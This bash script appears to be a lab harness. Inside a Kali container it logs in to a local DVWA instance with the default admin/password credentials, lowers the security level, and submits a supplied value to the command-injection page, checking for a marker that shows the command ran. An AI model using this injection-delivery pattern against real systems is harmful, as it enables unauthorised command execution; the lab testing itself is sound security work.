#!/usr/bin/env bash
# Usage: dvwa_exec.sh IP_FIELD MARKER [-A USER_AGENT] [-n ENCODED_NOTE].
# Logs in to DVWA (low security) from gd-kali, then posts
# ip=$1 to the command-injection page. $1 stays one argv item (no nested shell).
# -A sets the User-Agent; -n adds ?note=ENCODED_NOTE (already URL-encoded) to the path.
set -euo pipefail
usage(){ echo "usage: $0 IP_FIELD MARKER [-A USER_AGENT] [-n ENCODED_NOTE]" >&2; exit 2; }
[ "$#" -ge 2 ] || usage
IP=$1; MARK=$2; shift 2
UA=(); URL=http://gd-dvwa/vulnerabilities/exec/
while [ "$#" -gt 0 ]; do
  [ "$#" -ge 2 ] || usage
  case "$1" in
    -A) UA=(-A "$2") ;;
    -n) URL="$URL?note=$2" ;;
    *) usage ;;
  esac
  shift 2
done
VM=gd-lab

limactl shell "$VM" -- sudo docker exec gd-kali sh -c '
set -e
C=/tmp/dvwa.cookies; rm -f $C
tok(){ grep -oP "user_token. value=.\K[a-f0-9]+"; }
T=$(curl -s -m 30 -c $C http://gd-dvwa/login.php | tok)
curl -s -m 30 -b $C -c $C -d "username=admin&password=password&Login=Login&user_token=$T" http://gd-dvwa/login.php -o /dev/null
T=$(curl -s -m 30 -b $C -c $C http://gd-dvwa/setup.php | tok)
curl -s -m 30 -b $C -c $C -d "create_db=Create+%2F+Reset+Database&user_token=$T" http://gd-dvwa/setup.php -o /dev/null
T=$(curl -s -m 30 -c $C http://gd-dvwa/login.php | tok)
curl -s -m 30 -b $C -c $C -d "username=admin&password=password&Login=Login&user_token=$T" http://gd-dvwa/login.php -o /dev/null
T=$(curl -s -m 30 -b $C -c $C http://gd-dvwa/security.php | tok)
curl -s -m 30 -b $C -c $C -d "security=low&seclev_submit=Submit&user_token=$T" http://gd-dvwa/security.php -o /dev/null
'

resp=$(limactl shell "$VM" -- sudo docker exec gd-kali curl -s -m 90 \
  -b /tmp/dvwa.cookies -c /tmp/dvwa.cookies \
  ${UA[@]+"${UA[@]}"} --data-urlencode "ip=$IP" --data-urlencode "Submit=Submit" \
  "$URL")
printf '%s' "$resp" | grep -qF "ref-$MARK" || { echo "FAIL: response lacks ref-$MARK (command did not run)" >&2; exit 1; }
